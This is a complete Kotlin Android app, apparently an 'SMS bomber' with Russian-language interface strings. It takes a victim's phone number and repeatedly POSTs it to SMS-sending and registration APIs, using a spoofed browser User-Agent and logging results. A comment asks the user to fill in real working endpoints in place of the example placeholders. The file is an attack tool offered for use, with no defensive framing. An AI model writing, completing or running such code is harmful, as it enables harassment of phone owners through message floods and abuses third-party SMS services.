package com.demo.smsbomber

import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {

    private val client = OkHttpClient.Builder()
        .connectTimeout(5, TimeUnit.SECONDS)
        .readTimeout(5, TimeUnit.SECONDS)
        .build()

    // Вставь сюда рабочие URL (API), которые принимают POST-запросы с номером
    private val urls = listOf(
        "https://api.example1.com/send",
        "https://api.example2.com/register"
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(50, 50, 50, 50)
        }
        
        val etPhone = EditText(this).apply {
            hint = "Введите номер (+380...)"
            inputType = android.text.InputType.TYPE_CLASS_PHONE
        }
        
        val btnStart = Button(this).apply {
            text = "НАЧАТЬ"
        }
        
        val tvLog = TextView(this).apply {
            text = "Лог..."
            setPadding(0, 30, 0, 0)
        }

        layout.addView(etPhone)
        layout.addView(btnStart)
        layout.addView(tvLog)
        setContentView(layout)

        val handler = Handler(Looper.getMainLooper())

        btnStart.setOnClickListener {
            val phone = etPhone.text.toString().trim()
            if (phone.length < 10) {
                tvLog.text = "Введи нормальный номер"
                return@setOnClickListener
            }

            btnStart.isEnabled = false
            tvLog.text = "Начинаю штурм...\n"

            Thread {
                for (i in 1..5) {
                    for (url in urls) {
                        val json = "{\"phone\": \"$phone\"}"
                        val body = json.toRequestBody("application/json".toMediaType())
                        
                        val request = Request.Builder()
                            .url(url)
                            .post(body)
                            .addHeader("User-Agent", "Mozilla/5.0 (Linux; Android 10)")
                            .build()

                        try {
                            val response = client.newCall(request).execute()
                            handler.post {
                                tvLog.append("\n[+] ${request.url.host}: ${response.code}")
                            }
                        } catch (e: Exception) {
                            handler.post {
                                tvLog.append("\n[-] ${request.url.host}: Ошибка")
                            }
                        }
                        Thread.sleep(100)
                    }
                }
                handler.post {
                    tvLog.append("\n\n[!] Готово.")
                    btnStart.isEnabled = true
                }
            }.start()
        }
    }
}
